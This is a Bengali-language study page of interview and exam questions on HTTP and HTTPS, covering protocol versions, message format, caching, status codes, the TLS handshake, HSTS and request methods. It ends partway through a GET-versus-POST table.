---
sidebar_position: 1
title: 'HTTP & HTTPS'
---

## 98. What are HTTP and HTTPS protocols?

```mermaid
flowchart LR
    HTTP[HTTP message] --> Plain[Plain transport, commonly port 80]
    HTTP --> TLS[TLS-protected HTTPS]
    TLS --> Auth[Server authentication]
    TLS --> Secure[Encryption and integrity]
    Secure --> P443[Commonly port 443]
```

**HTTP (HyperText Transfer Protocol)** হলো ইন্টারনেটে ক্লায়েন্ট (ব্রাউজার) এবং সার্ভারের মধ্যে তথ্য আদান-প্রদান করার মূল প্রোটোকল। এটি রিকোয়েস্ট-রেসপন্স মডেলে কাজ করে এবং পোর্ট 80 ব্যবহার করে।
**HTTPS (HTTP Secure)** হলো HTTP এরই নিরাপদ বা এনক্রিপ্ট করা ভার্সন। এটি ডেটার নিরাপত্তা দিতে TLS প্রোটোকল যুক্ত করে এবং পোর্ট 443 ব্যবহার করে।

### What is the difference between HTTP/1.0, HTTP/1.1, HTTP/2, and HTTP/3?

| ভার্সন | বৈশিষ্ট্য এবং পার্থক্য |
|---|---|
| **HTTP/1.0** | প্রতিটি রিকোয়েস্টের জন্য নতুন TCP কানেকশন তৈরি করতে হতো এবং রেসপন্স পেলে তা বন্ধ হয়ে যেত। এটি অনেক স্লো ছিল। |
| **HTTP/1.1** | **Keep-Alive** অপশন নিয়ে আসে। একই TCP কানেকশন খোলা রেখে পর পর একাধিক রিকোয়েস্ট পাঠানো যায়। তবে "Head-of-Line Blocking" সমস্যা ছিল (আগের রিকোয়েস্ট ঝুলে থাকলে পরেরগুলো আটকে যেত)। |
| **HTTP/2** | **Multiplexing** নিয়ে আসে। অর্থাৎ, একটিমাত্র TCP কানেকশনের ভেতর দিয়ে একসাথে অনেকগুলো রিকোয়েস্ট এবং রেসপন্স প্যারালালি এবং বাইনারি ফরমেটে পাঠানো সম্ভব। পেজ লোড ফাস্ট হয়। |
| **HTTP/3** | TCP কে পুরোপুরি বাদ দিয়ে **UDP-ভিত্তিক QUIC প্রোটোকল** ব্যবহার শুরু করে। এটি কানেকশন ওভারহেড কমিয়ে কম লেটেন্সির সুবিধা দেয় (নতুন connection-এ 1-RTT handshake, আগের session resume করলে 0-RTT)। |

### What protocol does HTTP/3 use instead of TCP, and why?

HTTP/3 ট্রান্সপোর্ট লেয়ার প্রোটোকল হিসেবে TCP-এর পরিবর্তে **QUIC (Quick UDP Internet Connections)** প্রোটোকল ব্যবহার করে, যা মূলত UDP এর ওপর তৈরি। (পূর্ণরূপটি Google-এর আদি সংস্করণের; IETF QUIC — RFC 9000 — এ নামটি আর acronym নয়।)
- **কেন?** TCP তে কানেকশন তৈরি করতে 3-way Handshake এবং এনক্রিপশনের জন্য TLS Handshake মিলে অনেক সময় নষ্ট হতো। এছাড়া TCP-তে একটি প্যাকেটে এরর হলে পুরো কানেকশন আটকে যেত। QUIC ব্যবহার করে UDP-এর গতির সাথে ইন-বিল্ট এনক্রিপশন এবং মাল্টিপ্লেক্সিং যুক্ত করে এই ল্যাটেন্সি সমস্যাগুলো দূর করা হয়েছে।

### What is the format of an HTTP message?

```text
POST /api/users HTTP/1.1            ← request line: method, target, version
Host: api.example.com               ← header fields (name: value)
Content-Type: application/json
Content-Length: 25
                                    ← empty line (CRLF) — header শেষ
{"name":"Rahim","age":30}           ← body (25 bytes)

HTTP/1.1 201 Created                ← status line: version, code, reason phrase
Location: /api/users/42
Content-Length: 0
```

- HTTP/1.x text-based, প্রতিটি line CRLF দিয়ে শেষ। HTTP/2 ও HTTP/3 একই semantics binary frame-এ পাঠায়; সেখানে method/path/status pseudo-header (`:method`, `:path`, `:status`, `:authority`)।
- Body length জানানো হয় `Content-Length` অথবা `Transfer-Encoding: chunked` (HTTP/1.1) দিয়ে।

**Exam trap:** Header ও body-র মাঝে একটি ফাঁকা line (CRLF) থাকে। Reason phrase ("OK") ঐচ্ছিক; HTTP/2-তে নেই।

**Exam trap:** HTTPS আলাদা protocol নয় — একই HTTP, TLS-এর ভেতরে (TLS বসে HTTP ও TCP-এর মাঝে)। HTTP/3 TCP নয়, UDP 443-এর উপর QUIC ব্যবহার করে। HTTP/2-এর multiplexing application-level HOL blocking দূর করে, কিন্তু TCP-level HOL blocking থাকে।

---

## 99. What happens during an HTTP request-response cycle?

```mermaid
sequenceDiagram
    participant B as Browser
    participant D as DNS
    participant L as Load balancer
    participant A as Application
    B->>D: Resolve hostname
    D-->>B: IP address
    B->>L: Connect, TLS, HTTP request
    L->>A: Forward request
    A-->>L: Status, headers and body
    L-->>B: HTTP response
    Note over B: Parse, fetch subresources, render
```

```text
URL type → DNS → TCP → TLS → Request → Server → Response → Render
```

#### Step by Step

#### 1. DNS Resolution

```text
google.com → কোথায়?
Browser cache → OS cache/hosts → Resolver (ISP/8.8.8.8) → Root → TLD → Authoritative
                                                                            │
                                                                            ▼
                                                                   142.250.190.46 ✅
```

#### 2. TCP + TLS

```text
TCP:  SYN → SYN-ACK → ACK        (connection)
TLS:  ClientHello → ServerHello  (encryption)
```

#### 3. HTTP Request পাঠানো

```text
GET /search?q=hello HTTP/1.1
Host: www.google.com
User-Agent: Chrome/120
Accept: text/html
Cookie: SID=abc123
```

#### 4. Server Process করে

```text
Load Balancer → Web Server → App Server → DB/Cache
                                              │
                                         Response তৈরি
```

#### 5. HTTP Response আসে

```text
HTTP/1.1 200 OK
Content-Type: text/html
Content-Encoding: gzip
<!DOCTYPE html>...
```

#### 6. Browser Render করে

```text
HTML parse → DOM
CSS parse  → CSSOM
DOM+CSSOM  → Render Tree → Paint 🎨
```

---

#### Status Codes — মনে রাখুন

```text
2xx → ✅ Success        (200 OK, 201 Created)
3xx → 🔀 Redirect       (301 Permanent, 304 Cached)
4xx → ❌ Client Error   (401, 403, 404, 429)
5xx → 💥 Server Error   (500, 502, 503)
```

---

#### HTTP Versions

```text
HTTP/1.1 → Keep-Alive, কিন্তু HOL blocking
HTTP/2   → Multiplexing, Header compression
HTTP/3   → QUIC (UDP), fastest 🚀
```

### What is the role of the Host header in HTTP/1.1?

#### সমস্যাটা কী ছিল?

HTTP/1.0 তে Host header বাধ্যতামূলক ছিল না (spec-এ ছিল না)। তখন:

```text
Client → TCP connect করে IP: 192.168.1.1
Client → "GET /index.html দাও"
Server ভাবে: "কোন website এর জন্য? জানি না!"
```

**একটা IP তে তখন একটাই website হোস্ট করা যেত।**

---

#### Host Header কী Solve করে?

আজকে একটা server এ হাজারো website থাকতে পারে — সবার **একই IP:**

```text
IP: 104.21.30.45 এ আছে:
  → site-a.com
  → site-b.com
  → site-c.com
  → আরো হাজারটা!
```

Host header বলে দেয় **"এই IP তে কোন website চাই:"**

```text
GET /index.html HTTP/1.1
Host: google.com          ← এটাই key!
```

---

#### Virtual Hosting — Host Header এর আসল জাদু

```text
CLIENT                         SERVER (104.21.30.45)
  │                                │
  │  GET / HTTP/1.1                │
  │  Host: site-a.com ────────────▶│
  │                                │ Host দেখে route করে
  │                                ├──▶ site-a.com files
  │                                │
  │  GET / HTTP/1.1                │
  │  Host: site-b.com ────────────▶│
  │                                ├──▶ site-b.com files
  │                                │
  │  GET / HTTP/1.1                │
  │  Host: site-c.com ────────────▶│
  │                                └──▶ site-c.com files
```

Server **একই IP থেকে** তিনটা আলাদা website serve করলো! এটাকেই বলে **Virtual Hosting।**

---

#### Host Header Mandatory — কেন?

HTTP/1.1 এ Host header **mandatory** — না দিলে:

```text
GET / HTTP/1.1
(Host নেই!)
Server → 400 Bad Request ❌
```

RFC 2616 (এখন RFC 9112) clearly বলে: **"HTTP/1.1 request must include a Host header"**

---

#### Real Request এ কেমন দেখায়

```text
GET /search?q=hello HTTP/1.1
Host: www.google.com          ← domain + optional port
User-Agent: Chrome/120
Accept: text/html
```

Port সহ:

```text
GET / HTTP/1.1
Host: localhost:3000          ← development এ এভাবে
```

---

#### Host Header ছাড়া আর কে Use করে?

Reverse Proxy / Load Balancer:

```text
Client → "Host: api.example.com"
              │
         Nginx/HAProxy
              │
         Host দেখে route করে:
         api.example.com  → Backend Server A
         web.example.com  → Backend Server B
         cdn.example.com  → CDN Server
```

CDN:

```text
Host: example.com আসলে →
CDN জানে কোন origin server থেকে content আনতে হবে
```

---

#### HTTP/2 এ কী হলো?

HTTP/2 তে Host header replace হয়েছে **:authority** pseudo-header দিয়ে:

```text
HTTP/1.1:             HTTP/2:
Host: google.com  →   :authority: google.com
```

- HTTPS-এ server কোন certificate দেবে তা ঠিক হয় HTTP request আসার **আগেই**, TLS ClientHello-র **SNI (Server Name Indication)** দেখে — Host header তখনো encrypted request-এর ভেতরে।

### How does persistent connection (keep-alive) work in HTTP/1.1?

HTTP/1.1-এ ডিফল্টভাবেই কানেকশনগুলো **Persistent (দীর্ঘস্থায়ী)** হয়।
- যখন ব্রাউজার প্রথমবার একটি HTML পেজ রিকোয়েস্ট করে, সার্ভার পেজটি রেসপন্স হিসেবে দিয়ে দেয় কিন্তু TCP কানেকশনটি বন্ধ করে দেয় না।
- ব্রাউজার সেই পেজ পড়ে যখন দেখে যে এখানে আরও 10টি ছবি এবং সিএসএস (CSS) এর লিংক আছে, তখন ব্রাউজার নতুন করে হ্যান্ডশেক না করে ওই একই খোলা connection দিয়ে বাকি রিকোয়েস্টগুলো (সাধারণত একটির response শেষে পরেরটি) পাঠায়; parallelism-এর জন্য browser host-প্রতি প্রায় 6টি connection খোলে। (Pipelining — উত্তরের অপেক্ষা না করে পরপর request পাঠানো — spec-এ থাকলেও HOL blocking-এর কারণে browser-এ বন্ধ।) কাজ শেষ হলে নির্দিষ্ট টাইমআউট পর সার্ভার কানেকশনটি ড্রপ করে।

### How does HTTP caching work (Cache-Control, ETag, 304)?

| Header | কাজ |
|---|---|
| `Cache-Control: max-age=3600` | 3600 s পর্যন্ত fresh — server-কে জিজ্ঞাসা না করেই ব্যবহার |
| `no-cache` | Store করা যায়, কিন্তু ব্যবহারের আগে প্রতিবার revalidate |
| `no-store` | একেবারেই store করা যাবে না (sensitive data) |
| `private` / `public` | শুধু browser cache / shared (CDN, proxy) cache-ও |
| `ETag: "v5"` | Resource version-এর identifier |
| `Last-Modified` | শেষ পরিবর্তনের সময় |

Revalidation:

```text
Request : GET /app.js   If-None-Match: "v5"
Response: 304 Not Modified (body নেই) → browser cached copy ব্যবহার করে
          অথবা 200 OK + নতুন body + ETag: "v6"
(Last-Modified এর জোড়া: If-Modified-Since)
```

**Exam trap:** `no-cache` মানে "cache করবেন না" নয় — "revalidate না করে ব্যবহার করবেন না"। Store নিষেধ করে `no-store`।

**Exam trap:** Keep-alive (persistent connection) মানে একই connection reuse — একসাথে একাধিক response নয় (সেটা HTTP/2 multiplexing)। HTTPS-এ hostname প্রথম যায় SNI-তে, Host header-এ নয়।

---

## 100. What are HTTP status codes (200 OK, 404 Not Found, 500 Internal Server Error)?

সার্ভার রিকোয়েস্টের ফলাফল কী হলো, তা সংক্ষেপে বোঝাতে 3-ডিজিটের স্ট্যাটাস কোড পাঠায়। এগুলো 5টি ক্লাসে বিভক্ত:
- `1xx`: Informational (রিকোয়েস্ট গ্রহণ করা হয়েছে, প্রসেস চলছে)
- `2xx`: Success (সফলভাবে সম্পন্ন হয়েছে)
- `3xx`: Redirection (আপনার চাওয়া ডেটা অন্য ঠিকানায় মুভ হয়েছে)
- `4xx`: Client Error (ক্লায়েন্টের অর্থাৎ ইউজারের রিকোয়েস্ট ভুল ছিল)
- `5xx`: Server Error (সার্ভার request পূরণ করতে পারেনি — code error, overload বা upstream সমস্যা)

### Which HTTP status codes should you know?

| Code | Name | কখন |
|---|---|---|
| 100 | Continue | `Expect: 100-continue` — বড় body পাঠানোর আগে অনুমতি |
| 101 | Switching Protocols | `Upgrade` সফল (যেমন WebSocket) |
| 103 | Early Hints | Final response-এর আগে preload hint |
| 200 | OK | সফল |
| 201 | Created | নতুন resource তৈরি, সাধারণত `Location` header সহ |
| 202 | Accepted | গ্রহণ করা হয়েছে, processing পরে (async) |
| 204 | No Content | সফল, body নেই (যেমন DELETE) |
| 206 | Partial Content | `Range` request (resume download, video seek) |
| 301 | Moved Permanently | স্থায়ী redirect; client POST-কে GET-এ বদলে ফেলতে পারে |
| 302 | Found | অস্থায়ী redirect; একই method-বদলের সম্ভাবনা |
| 303 | See Other | সবসময় GET দিয়ে নতুন URL (POST-redirect-GET) |
| 304 | Not Modified | Conditional request; cached copy ব্যবহার করুন |
| 307 | Temporary Redirect | অস্থায়ী, **method ও body অপরিবর্তিত** |
| 308 | Permanent Redirect | স্থায়ী, **method ও body অপরিবর্তিত** |
| 400 | Bad Request | Malformed syntax / invalid input |
| 401 | Unauthorized | Authentication নেই বা invalid; `WWW-Authenticate` header সহ |
| 403 | Forbidden | পরিচয় জানা বা অপ্রাসঙ্গিক, কিন্তু অনুমতি নেই |
| 404 | Not Found | Resource নেই (বা লুকানো) |
| 405 | Method Not Allowed | Method সমর্থিত নয়; `Allow` header সহ |
| 408 | Request Timeout | Client request সম্পূর্ণ পাঠায়নি |
| 409 | Conflict | State conflict (duplicate, version mismatch) |
| 410 | Gone | স্থায়ীভাবে সরানো |
| 413 | Content Too Large | Body খুব বড় |
| 415 | Unsupported Media Type | `Content-Type` সমর্থিত নয় |
| 422 | Unprocessable Content | Syntax ঠিক, validation ব্যর্থ |
| 429 | Too Many Requests | Rate limit; `Retry-After` সহ |
| 500 | Internal Server Error | Server-এ অপ্রত্যাশিত error |
| 501 | Not Implemented | Server method-টাই চেনে না |
| 502 | Bad Gateway | Proxy/gateway upstream থেকে invalid response পেয়েছে বা connect করতে পারেনি |
| 503 | Service Unavailable | Overload বা maintenance; `Retry-After` থাকতে পারে |
| 504 | Gateway Timeout | Proxy upstream-এর উত্তরের জন্য সময়মতো পায়নি |

Classes: **1xx** informational, **2xx** success, **3xx** redirection, **4xx** client error, **5xx** server error (code bug ছাড়াও overload/upstream সমস্যা)।

**Exam trap:** 405 (method নেই) বনাম 501 (server method চেনেই না)। 304-এ কখনো body থাকে না।

### What is the difference between 401 Unauthorized and 403 Forbidden?

- **401 Unauthorized:** ইউজার সিস্টেমে লগইন বা অথেনটিকেটেড নয়। অর্থাৎ সার্ভার বলে, "আমি জানি না আপনি কে, আগে লগইন করে টোকেন নিয়ে আসুন।" (Response-এ `WWW-Authenticate` header থাকে; নাম "Unauthorized" হলেও অর্থ আসলে unauthenticated।)
- **403 Forbidden:** ইউজার সিস্টেমে লগইন করা আছে এবং সার্ভার তাকে চেনে, কিন্তু ওই নির্দিষ্ট ফোল্ডার বা রিসোর্স এক্সেস করার পারমিশন ইউজারের নেই। সার্ভার বলে, "আমি জানি আপনি কে, কিন্তু আপনার এখানে ঢোকার অনুমতি নেই।"

### What is the difference between 301 and 302 redirects?

- **301 Moved Permanently:** ইউজার যে পেজ চাচ্ছে তা চিরকালের জন্য নতুন ঠিকানায় মুভ করা হয়েছে। গুগল বা সার্চ ইঞ্জিনগুলো এই কোড দেখলে তাদের সার্চ রেজাল্টও আপডেট করে নেয়।
- **302 Found (temporary redirect):** ওই পেজটি সাময়িকভাবে অন্য ঠিকানায় পাঠানো হচ্ছে। যেমন, ওয়েবসাইট মেইনটেনেন্স চলার সময় একটি টেম্পরারি পেজে ইউজারকে পাঠানো। সার্চ ইঞ্জিন এখানে ইনডেক্স আপডেট করে না।
- **303 / 307 / 308:** 301/302-তে browser POST-কে GET-এ বদলে ফেলতে পারে। 303 সবসময় GET দিয়ে নতুন URL আনে (POST-redirect-GET); 307 (temporary) ও 308 (permanent) method ও body অপরিবর্তিত রাখে।

| | Permanent | Temporary |
|---|---|---|
| Method বদলাতে পারে (POST → GET) | 301 | 302 |
| Method বদলায় না | 308 | 307 |
| সবসময় GET-এ বদলায় | — | 303 |

- Permanent redirect browser cache করে এবং search engine index update করে; temporary নয়।
- HTTP → HTTPS redirect সাধারণত 301/308, সাথে HSTS।

### When would you use 429 Too Many Requests?

যখন কোনো ইউজার বা ক্লায়েন্ট এপিআই (API) সার্ভারের কাছে নির্দিষ্ট সময়ের মধ্যে মাত্রাতিরিক্ত রিকোয়েস্ট (Spamming বা DDoS) পাঠাতে থাকে, তখন রেট লিমিটিং (Rate Limiting) মেকানিজম ক্লায়েন্টকে ব্লক করে `429 Too Many Requests` স্ট্যাটাস কোড দেয়। এর সাথে `Retry-After` হেডার দিয়ে বলে দেওয়া যায় কতক্ষণ পর সে আবার রিকোয়েস্ট করতে পারবে।

### What is the difference between a 502 Bad Gateway and a 504 Gateway Timeout?

উভয় কোডই মূলত Nginx বা লোড ব্যালেন্সারের মতো প্রক্সি সার্ভার থেকে আসে, যখন পেছনের মূল সার্ভারে (যেমন Node.js বা PHP) সমস্যা থাকে।
- **502 Bad Gateway:** রিভার্স প্রক্সি পেছনের ব্যাকএন্ড সার্ভারের কাছে রিকোয়েস্ট পাঠিয়েছিল, কিন্তু ব্যাকএন্ড সার্ভার একটি ইনভ্যালিড (ভুল) রেসপন্স দিয়েছে বা ব্যাকএন্ড সার্ভার ক্র্যাশ করে বন্ধ আছে।
- **504 Gateway Timeout:** রিভার্স প্রক্সি ব্যাকএন্ডকে রিকোয়েস্ট পাঠিয়েছিল এবং ডাটা পাওয়ার অপেক্ষায় বসে ছিল, কিন্তু ব্যাকএন্ড সার্ভার এতটাই বিজি বা স্লো হয়ে গেছে যে নির্দিষ্ট সময়ের মধ্যে কোনো রেসপন্সই দিতে পারেনি।
- **503 Service Unavailable:** Server overload বা maintenance-এ; healthy backend নেই। `Retry-After` থাকতে পারে।

### Why do browsers show "Your connection is not private" for SSL errors?

ব্রাউজারের এই মেসেজটি `401 Unauthorized` এরর এর কারণে আসে না — `401` হলো অ্যাপ্লিকেশন লেভেলের এপিআই রেসপন্স। "Your connection is not private" লেখাটি আসে যখন একটি ওয়েবসাইটের **TLS সার্টিফিকেট** অবৈধ, এক্সপায়ারড বা ট্রাস্টেড না হয় (সার্টিফিকেট এরর)। ব্রাউজার সিকিউরিটি রিস্ক মনে করে আপনাকে সতর্ক করে।

**Exam trap:** 302-এর reason phrase "Found"; "Temporary Redirect" হলো 307। 401 = unauthenticated, 403 = authenticated কিন্তু অনুমতি নেই। "Your connection is not private" কোনো HTTP status নয় — certificate error, যা HTTP request-এর আগেই ঘটে।

---

## 101. What is SSL/TLS, and how does it secure data during transmission?

```mermaid
flowchart LR
    Cert[Certificate validation] --> Auth[Server authenticated]
    KX[Ephemeral key exchange] --> Keys[Shared session keys]
    Auth --> Channel[Secure channel]
    Keys --> Channel
    Channel --> Enc[Confidentiality]
    Channel --> Int[Integrity via AEAD tag]
```

> TLS হলো **internet এর security layer** — data পাঠানোর আগে encrypt করে, পৌঁছানোর পরে decrypt করে। কেউ মাঝপথে দেখলেও বুঝতে পারবে না।

#### TLS কী কী Problem Solve করে?

```text
Without TLS:
Attacker মাঝপথে বসে আছে (Man in the Middle)
You → "password=abc123" → [ATTACKER SEES!] → Server
                              😱
With TLS:
You → "x#9$kL@2mN!" → [ATTACKER SEES GIBBERISH] → Server
                              🔒
```

TLS তিনটা guarantee দেয়:

```text
1. 🔒 Confidentiality  → কেউ পড়তে পারবে না
2. ✅ Integrity        → কেউ বদলাতে পারবে না
3. 🪪 Authentication   → সত্যিই google.com কিনা verify
```

---

#### TLS কীভাবে কাজ করে — Step by Step

#### Step 1: Certificate — পরিচয় প্রমাণ

Server একটা **Digital Certificate** দেখায়:

```text
┌─────────────────────────────────────┐
│         TLS Certificate             │
├─────────────────────────────────────┤
│ Subject:  www.example.com           │
│ Issued by: DigiCert Inc             │
│ Valid:     Jan 2026 - Jan 2027      │
│ Public Key: [RSA 2048-bit key]      │
│ Signature: [DigiCert এর signature] │
└─────────────────────────────────────┘
```

Browser verify করে:

```text
DigiCert trusted CA? ✅
Signature valid?     ✅
Domain match?        ✅
Expired?             ❌ না
→ Certificate trusted! ✅
```

**CA (Certificate Authority)** হলো trusted third party — DigiCert, Let's Encrypt, Sectigo (আগের Comodo CA) ইত্যাদি।

---

#### Step 2: Key Exchange — Secret Share করা

দুজন মিলে একটা **shared secret** বানায় — কেউ জানতে পারে না।

#### Step 3: Encryption — Data Scramble করা

Shared secret থেকে **symmetric key** বানায়, তারপর data encrypt করে:

```text
Plaintext:  "password=hello123"
Key:        [shared secret থেকে derived]
Algorithm:  AES-256-GCM
Ciphertext: "7f3#kL9$mN2@pQ8..."
```

Receiver একই key দিয়ে decrypt করে:

```text
"7f3#kL9$mN2@pQ8..." → "password=hello123" ✅
```

---

#### Step 4: MAC — Integrity Check

Data বদলানো হয়েছে কিনা detect করতে **Message Authentication Code:**

```text
Data পাঠানোর সময়:
Authentication tag = AEAD(key, nonce, encrypted data)
পাঠাও: [data] + [MAC]
Receiver এ:
MAC recompute করো
Match করলে → data intact ✅
Match না করলে → কেউ বদলেছে! ❌ DROP
```

---

#### Symmetric vs Asymmetric — দুটোই লাগে কেন?

```text
Asymmetric (Public/Private Key):
✅ Key securely exchange করা যায়
❌ অনেক slow (orders of magnitude slower)
→ শুধু handshake এ use হয়

Symmetric (Shared Key):
✅ অনেক fast
❌ Key আগে থেকে share করতে হয়
→ actual data encrypt এ use হয়

TLS দুটো combine করে:
Asymmetric দিয়ে → Symmetric key agree করো (ECDHE) ও server authenticate করো
Symmetric দিয়ে → Data encrypt করো 🚀
```

---

#### Full TLS 1.3 Flow

```text
CLIENT                          SERVER
  │                               │
  │──── ClientHello ─────────────▶│
  │     + DH Key Share            │
  │                               │
  │◀─── ServerHello + DH Key Share ─│
  │◀─── {EncryptedExtensions} ────│
  │◀─── {Certificate} ────────────│ "এই আমার পরিচয়"
  │◀─── {CertificateVerify} ──────│ "private key আমার কাছে"
  │◀─── {Finished} ───────────────│
  │                               │
  │  Certificate verify করো      │
  │  Shared secret compute করো   │
  │                               │
  │──── Finished ────────────────▶│
  │──── Encrypted Data ──────────▶│ 🔒
  │◀─── Encrypted Response ───────│ 🔒

{ } = encrypted (ServerHello-র পরেই handshake key তৈরি হয়,
      তাই TLS 1.3-এ certificate-ও encrypted)
```

- **CertificateVerify** = handshake transcript-এর উপর server-এর private key দিয়ে signature — প্রমাণ করে certificate-এর মালিক সত্যিই এই server।

---

#### HTTPS = HTTP + TLS

```text
HTTP  → Plain text, কেউ দেখতে পায়
HTTPS → TLS এর ভেতরে HTTP, encrypted
URL:  http://  → Port 80,  no encryption
      https:// → Port 443, TLS encrypted
```

Browser এ দেখুন:

```text
🔒 https://google.com  → TLS active, safe
⚠️  http://google.com  → No encryption, careful!
```

---

#### Common Attacks TLS থেকে বাঁচায়

```text
Attack                  TLS এর Defense
────────────────────────────────────────────────
Man-in-the-Middle   →   Certificate verify করে
Eavesdropping       →   Encryption
Data Tampering      →   AEAD tag (পুরোনো TLS 1.2 CBC suite-এ HMAC)
Replay Attack       →   Session-unique nonces
Downgrade Attack    →   TLS 1.3 এ weak cipher নেই + Finished-এ transcript MAC
```

```text
TLS = তিনটা জিনিস নিশ্চিত করে
🪪 Authentication  → "আপনি কি সত্যিই google.com?"
                      Certificate দিয়ে prove করো
🔒 Confidentiality → "কেউ পড়তে পারবে না"
                      AES encryption দিয়ে
✅ Integrity        → "কেউ বদলাতে পারবে না"
                      AEAD tag দিয়ে (TLS 1.3)
```

### What is the difference between SSL and TLS?

- **SSL:** 1990 এর দশকে তৈরি প্রথম দিকের সিকিউরিটি প্রোটোকল (SSL 2.0, SSL 3.0)। এগুলোতে অনেক সিকিউরিটি দুর্বলতা বের হওয়ার পর এগুলো পুরোপুরি বাতিল (Deprecated) ঘোষণা করা হয়েছে।
- **TLS:** এটি মূলত SSL এরই আপডেট করা, নতুন এবং অনেক বেশি সিকিউর ভার্সন (বর্তমানে TLS 1.2 এবং 1.3 ব্যবহৃত হয়; SSL 1.0 কখনো release হয়নি, SSL 2.0/3.0 prohibited, আর TLS 1.0 ও 1.1-ও 2021-এ deprecated — RFC 8996)। সবাই এখনও মুখে "SSL Certificate" বললেও ভেতরে ভেতরে আসলে সবাই **TLS** প্রোটোকলই ব্যবহার করছে।

### Explain the difference between Symmetric and Asymmetric encryption during a TLS handshake

- **Asymmetric Encryption:** এখানে চাবি দুটি থাকে—একটি Public Key (সবাই জানে), আরেকটি Private Key (শুধু সার্ভার জানে)। পাবলিক কী দিয়ে এনক্রিপ্ট করা ডেটা শুধু প্রাইভেট কী দিয়েই ডিক্রিপ্ট করা যায়। এই পদ্ধতিটি স্লো। তাই TLS হ্যান্ডশেকের শুরুতে শুধু সিক্রেট শেয়ারিং বা সেশন কী (Session Key) বিনিময়ের কাজ করতে এই পদ্ধতি ব্যবহৃত হয়। (এটি TLS 1.2-এর RSA key exchange-এর বর্ণনা — client pre-master secret server-এর public key দিয়ে encrypt করে পাঠাত। TLS 1.3-এ এটি বাদ: দুই পক্ষ ECDHE দিয়ে নিজেরাই একই shared secret হিসাব করে, আর private key শুধু handshake **sign** করে।)
- **Symmetric Encryption:** এখানে তালা এবং চাবি একটাই। অর্থাৎ যে চাবি দিয়ে এনক্রিপ্ট করা হয়, ওই একই চাবি দিয়ে ডিক্রিপ্ট করতে হয়। এটি অনেক ফাস্ট। হ্যান্ডশেকের শেষে উভয় পক্ষ ওই শেয়ার করা চাবি (Session Key) দিয়ে বাকি সব ডেটা এই সিমেট্রিক পদ্ধতিতে আদান প্রদান করতে থাকে।

### What is the difference between TLS 1.2 and TLS 1.3?

| Aspect | TLS 1.2 (RFC 5246) | TLS 1.3 (RFC 8446) |
|---|---|---|
| Full handshake | 2 RTT | 1 RTT |
| Resumption | Session ID / ticket (1 RTT) | PSK; optional **0-RTT** early data |
| Key exchange | RSA key transport, DHE, ECDHE | শুধু (EC)DHE (ও PSK) → **forward secrecy বাধ্যতামূলক** |
| Ciphers | CBC, RC4, 3DES, SHA-1 ইত্যাদি অনুমোদিত ছিল | শুধু AEAD; মাত্র 5টি cipher suite |
| Certificate | Plaintext-এ যায় | Encrypted |
| বাদ পড়েছে | — | Compression, renegotiation, static RSA/DH, custom DH groups |

TLS 1.2 flow:

```text
C → S : ClientHello
S → C : ServerHello, Certificate, ServerKeyExchange, ServerHelloDone      (RTT 1)
C → S : ClientKeyExchange, ChangeCipherSpec, Finished
S → C : ChangeCipherSpec, Finished                                       (RTT 2)
C → S : Application data
```

- **0-RTT risk:** early data **replay** করা যায় (attacker একই encrypted request আবার পাঠাতে পারে), এবং এর forward secrecy দুর্বল। শুধু idempotent request (যেমন GET) 0-RTT-এ পাঠানো উচিত।
- **Forward secrecy (PFS):** প্রতি session-এ নতুন ephemeral key; পরে server-এর long-term private key ফাঁস হলেও আগের recorded session decrypt করা যায় না।

**Exam trap:** TLS 1.3-এ 0-RTT replay-প্রতিরোধী নয়। RSA key exchange-এ forward secrecy নেই; ECDHE-তে আছে।

### What are HSTS and ALPN?

- **HSTS (HTTP Strict Transport Security):** `Strict-Transport-Security: max-age=31536000; includeSubDomains; preload` — browser নির্দিষ্ট সময় ধরে site-টি শুধু HTTPS-এ খোলে, `http://` link নিজেই `https://`-এ রূপান্তর করে এবং certificate error bypass করতে দেয় না। **SSL stripping** (MITM HTTPS-কে HTTP-তে নামানো) ঠেকায়। প্রথম visit সুরক্ষিত করতে browser-এর **preload list**।
- **ALPN (Application-Layer Protocol Negotiation):** ClientHello-তে client নিজের সমর্থিত protocol (`h2`, `http/1.1`) জানায়, server একটি বেছে নেয় — বাড়তি RTT ছাড়া HTTP/2 negotiate হয়। HTTP/3 আবিষ্কার হয় `Alt-Svc` header বা DNS HTTPS record দিয়ে।

**Exam trap:** HSTS header শুধু HTTPS response-এ মানা হয়; HTTP response-এ পাঠালে browser উপেক্ষা করে।

---

## 102. What are request methods, HTTPS handshake, and Certificate Authorities?

- **Request Methods:** এগুলো বুঝায় ক্লায়েন্ট সার্ভারের কাছে কী ধরণের একশন করতে চাচ্ছে (যেমন `GET`, `POST`, `DELETE`)।
- **Certificate Authority (CA):** ইন্টারনেটে যে কেউ চাইলে নিজে নিজে একটি ফেক সার্টিফিকেট বানিয়ে বলতে পারে "আমিই ব্যাংক এশিয়া"। CA (যেমন Let's Encrypt, DigiCert) হলো থার্ড-পার্টি বিশ্বস্ত প্রতিষ্ঠান, যারা ভেরিফাই করে আসল সার্টিফিকেট ইস্যু করে দেয়। আর ব্রাউজারের ভেতর এই CA কোম্পানিগুলোর লিস্ট আগে থেকেই ট্রাস্টেড হিসেবে বসানো থাকে।

### What are the HTTP request methods and their properties?

| Method | কাজ | Safe | Idempotent | Cacheable | Request body |
|---|---|---|---|---|---|
| GET | Resource পড়া | Yes | Yes | Yes | Defined semantics নেই (এড়িয়ে চলুন) |
| HEAD | GET-এর মতো, শুধু headers | Yes | Yes | Yes | না |
| POST | Process / নতুন resource তৈরি | No | No | শুধু explicit freshness দিলে (বিরল) | Yes |
| PUT | নির্দিষ্ট URI-তে সম্পূর্ণ replace বা create | No | Yes | No | Yes |
| PATCH (RFC 5789) | আংশিক পরিবর্তন | No | No (guarantee নেই) | No | Yes |
| DELETE | Resource মুছে ফেলা | No | Yes | No | Defined semantics নেই |
| OPTIONS | সমর্থিত method/capability; CORS preflight | Yes | Yes | No | ঐচ্ছিক |
| TRACE | Request loop-back (diagnostic) | Yes | Yes | No | না |
| CONNECT | Proxy-র মাধ্যমে TCP tunnel (proxy দিয়ে HTTPS) | No | No | No | — |

- **Safe** = server state বদলায় না (read-only)। **Idempotent** = একই request N বার পাঠালে server state একবারের মতোই। সব safe method idempotent, কিন্তু উল্টোটা নয় (PUT, DELETE)।
- Production-এ TRACE সাধারণত disabled (Cross-Site Tracing)।

**Exam trap:** Idempotent methods: GET, HEAD, PUT, DELETE, OPTIONS, TRACE। POST ও PATCH নয়। DELETE দ্বিতীয়বার 404 দিলেও state একই — তাই idempotent।

### What is the difference between GET and POST?

| | GET | POST |
|---|---|---|
| Data কোথায় | URL query string | Request body |
